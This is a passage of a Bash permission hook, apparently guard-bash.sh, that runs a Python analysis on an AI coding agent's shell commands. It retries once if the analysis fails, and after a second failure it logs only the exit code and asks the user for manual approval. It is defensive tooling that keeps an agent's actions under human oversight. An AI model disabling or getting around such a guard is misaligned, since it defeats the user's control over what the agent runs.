# runs in (a freshly cloned or downloaded tree) could execute inside this hook on every Bash call. The hook never
# changes directory. The analysis reaches Python through descriptor 3, not as a `-c` argument: Linux refuses a
# single argument longer than 128 KiB (exit 126), and the analysis grew past that on 2026-12-16.
py_out="$("$PY" -I /dev/fd/3 3<<<"$py_script" <<<"$input" 2>/dev/null)"
py_status=$?

# A failure is almost always this file being rewritten while it ran (an edit of the guard in another session):
# read the analysis again from disk and retry once. Before this, such a race turned every safe
# command of every session into a prompt.
if [ "$py_status" -ne 0 ] || [ -z "$py_out" ]; then
  fresh="$(sed -n "/^IFS= read -r -d '' py_script <<'PYEOF' || true\$/,/^PYEOF\$/p" "${BASH_SOURCE[0]}" 2>/dev/null | sed '1d;$d')"
  if [ -n "$fresh" ]; then
    other="$(command -v python3 2>/dev/null || true)"  # the second try also uses the other interpreter
    py_out="$("${other:-$PY}" -I /dev/fd/3 3<<<"$fresh" <<<"$input" 2>/dev/null)"
    py_status=$?
  fi
fi

# Still failing after a fresh read: a real bug in the guard. Logged (exit code only — never the command or the
# input, which may hold a secret) and asked: a broken guard must be seen and fixed, not silently open.
if [ "$py_status" -ne 0 ] || [ -z "$py_out" ]; then
  { [ -n "${HOME:-}" ] && printf '%s guard-bash.sh failed twice (exit %s)\n' "$(date -u +%FT%TZ)" "$py_status" \
    >>"${HOME}/.claude/guard-errors.log"; } 2>/dev/null
  ask_json "guard-bash.sh: the analysis failed twice (exit ${py_status}), see ~/.claude/guard-errors.log; approve manually."
  exit 0
fi

printf '%s\n' "$py_out"
exit 0
